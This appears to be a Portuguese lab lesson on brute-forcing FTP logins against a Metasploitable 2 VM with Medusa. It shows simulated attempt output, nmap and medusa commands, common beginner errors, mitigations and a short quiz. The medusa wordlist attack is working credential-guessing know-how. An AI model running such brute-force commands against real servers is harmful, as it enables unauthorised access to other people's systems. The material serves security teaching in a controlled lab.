# Aula — Cenário FTP

> Material de estudo. A saída abaixo é de uma **simulação local**
> (`simulacao_ftp.py`), não de um teste real nas VMs.

## O que é o FTP e por que ele é o cenário 1

- FTP transfere arquivos e usa a **porta 21** para comandos/login.
- O login vai em **texto claro** (sem criptografia) e, na configuração
  vulnerável do laboratório, **não há bloqueio** por tentativas erradas.
- Por isso ele é o exemplo mais limpo de força bruta: testar, observar a
  resposta, repetir.

## O que o Medusa enxerga

Cada tentativa recebe um código de resposta do servidor:

- `530 Login incorrect.` = credencial recusada, continua testando
- `230 Login successful.` = credencial aceita, para (por causa do `-f`)

Saída da simulação local:

```
220 (simulacao) Servidor FTP pronto
[01] USER admin / PASS 123456 -> 530 Login incorrect.
[02] USER admin / PASS password -> 530 Login incorrect.
[03] USER admin / PASS msfadmin -> 530 Login incorrect.
[04] USER ftpuser / PASS 123456 -> 530 Login incorrect.
[05] USER ftpuser / PASS password -> 530 Login incorrect.
[06] USER ftpuser / PASS msfadmin -> 530 Login incorrect.
[07] USER msfadmin / PASS 123456 -> 530 Login incorrect.
[08] USER msfadmin / PASS password -> 530 Login incorrect.
[09] USER msfadmin / PASS msfadmin -> 230 Login successful.
--> Acesso obtido: msfadmin:msfadmin em 9 tentativas
```

## No laboratório real (quando as VMs estiverem prontas)

```bash
export TARGET=192.168.56.101          # IP do Metasploitable 2
nmap -sV -p 21 $TARGET                # confirma o FTP aberto e a versão
medusa -h $TARGET -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4 -f
ftp $TARGET                           # valida o acesso com a credencial achada
```

Evidências para o README: print do `nmap`, print do Medusa com
`ACCOUNT FOUND` e print do login FTP validado (ex.: comando `ls`).

## Erros comuns de iniciante

| Sintoma | Causa provável |
|---|---|
| Timeout / sem resposta | VMs em redes diferentes (NAT x host-only) ou IP errado |
| `0 hosts` / arquivo não encontrado | Caminho da wordlist errado (rode da raiz do repo) |
| Muitas tentativas, nenhum sucesso | Senha real fora da wordlist |
| Serviço cai / fica lento | Threads demais (`-t` alto); use 2–4 no laboratório |

## Mitigações para documentar

Migrar para **SFTP/FTPS**, desativar FTP e login anônimo se não forem
necessários, senhas fortes e únicas, bloqueio/atraso após falhas
(ex.: fail2ban), restringir por firewall e monitorar logs de login.

## Quiz rápido

1. Qual código FTP indica login aceito: 230 ou 530?
2. Para que serve a flag `-f` do Medusa?
3. Por que aumentar o `-t` nem sempre é melhor?
